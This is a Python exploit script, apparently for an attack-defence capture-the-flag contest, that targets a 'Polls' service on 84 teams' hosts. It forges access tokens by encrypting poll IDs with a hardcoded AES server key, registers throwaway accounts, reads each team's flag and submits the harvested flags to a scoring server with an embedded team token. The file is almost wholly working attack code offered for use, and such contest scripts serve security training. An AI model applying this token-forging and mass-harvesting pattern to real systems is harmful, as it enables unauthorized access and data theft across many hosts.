from Gare.Giacomo.Polls.utils.common import *
import json
import requests
import string
import os
from Crypto.Cipher import AES
from contextlib import contextmanager
import sys, getopt


submission_url = "http://10.10.0.1:8080/flags"
flag_ids_url = "http://10.10.0.1:8081/flagIds"
team_token = '904fa130adba8d8c862d3710f61ab7ac'
headers = {
    'X-Team-Token': team_token
}
timeout_t = 1
teams = 84

server_key = b"16_r4ndom_bytes!"
cmds = ["register","login","exit"]

class TimeoutException(Exception): pass

@contextmanager
def time_limit(seconds):
    def signal_handler(signum, frame):
        raise TimeoutException("Timed out!")
    signal.signal(signal.SIGALRM, signal_handler) # type: ignore
    signal.alarm(seconds) # type: ignore
    try:
        yield
    finally:
        signal.alarm(0) # type: ignore

def share_poll(flag_id):
	poll_id = flag_id['poll_id']
	username = flag_id['username']
	cipher = AES.new(server_key, AES.MODE_CBC)
	token = cipher.encrypt(poll_id.encode())
	token = cipher.iv + token
	return token.hex()

def get_flag_ids(cur_r,service):
    send_to = flag_ids_url+f'?service={service}&round='+str(cur_r)
    # print(send_to)
    response = requests.get(url=send_to)
    # print(response.text)
    flag_ids = json.loads(response.text)
    
    return flag_ids

def validate_string(inp, lb=5, ub=64, charset=string.ascii_letters+string.digits):
    if isinstance(inp, str):
        return all([c in charset for c in inp]) and len(inp) >= lb and len(inp) <= ub
    elif isinstance(inp, bytes):
        return all([bytes([c]) in charset.encode() for c in inp]) and len(inp) >= lb and len(inp) <= ub
    return False

def extract_flags(text: str) -> list[str]:
    pattern = r"[A-Z0-9]{31}="
    # pattern = r"^[A-Z0-9]{31}=$"
    flags = re.findall(pattern, text)
    return list(set(flags)) # Rimuove i duplicati

def exploit(team_id: str, token: str):
    try:
        with time_limit(5):
            rc = newRC(f"10.60.{team_id}.1:5000")

            username = os.urandom(4).hex()
            password = os.urandom(4).hex()

            sr(rc,['register',username,password],indl=b': ',outs=0)

            sr(rc,['use token',token,'access poll'],indl=b': ',outs=0)


            for _ in range(4):
                rc.recvline()

            poll_id = rc.recvline()[4:20].decode()
            # print(poll_id)

            sr(rc,['show',poll_id],indl=b': ',outs = 0)

            flag = rc.recvuntil(b'=').strip().decode()
            flag = flag.split('\n')
            flag = flag[0].strip()+flag[1].strip()
            print(flag)

            rc.close()
            return flag
    except:
        return ''

def run_all_exploits(cur_r: int):
    flag_ids = get_flag_ids(cur_r,'Polls')['Polls']
    tokens = {team_id: share_poll(flag_id[str(cur_r)]) for team_id, flag_id in flag_ids.items()}
    flags = []
    for i in range(84):
        try:
            token = tokens[str(i)]
            flag = exploit(str(i),token)
            flag = extract_flags(flag)
            flags.append(flag.pop())
        except:
            continue

    print(flags)
    return flags


def send_flags(flags: list[str]):
    response = requests.put(url=submission_url, headers=headers, json=flags, timeout=timeout_t)
    print(response.text)

def main():
    flags = run_all_exploits(int(sys.argv[1]))
    send_flags(flags)

main()